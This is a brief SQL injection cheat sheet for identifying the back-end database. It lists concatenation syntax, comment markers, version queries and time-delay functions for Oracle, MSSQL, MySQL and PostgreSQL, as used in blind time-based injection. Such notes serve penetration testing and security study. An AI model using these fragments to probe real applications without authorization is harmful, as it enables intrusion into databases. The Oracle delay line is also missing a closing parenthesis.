# SQLi - Database Identification

### Concatenation

```
'foo'||'bar' #oracle,Postgresql
'foo'+'bar' #MSSQL
'foo' 'bar' #mysql
```

### Comments

```
-- #oracle,mssql,Postgresql
/*blah*/ #mssql,mysql,postgresql
# #mysql
-- #mysql (space after the dashes)


```

### DB Version

```
SELECT banner FROM v$version #oracle
SELECT version FROM v$instance #oracle
SELECT @@version #MSSQL, MYSQL
SELECT version() #postgresql
```

### Time

```
dbms_pipe.receive_message(('a'),10 #oracle
WAITFOR DELAY '0:0:10' #mssql
SELECT pg_sleep(10) #postgresql
SELECT sleep(10) #mysql
```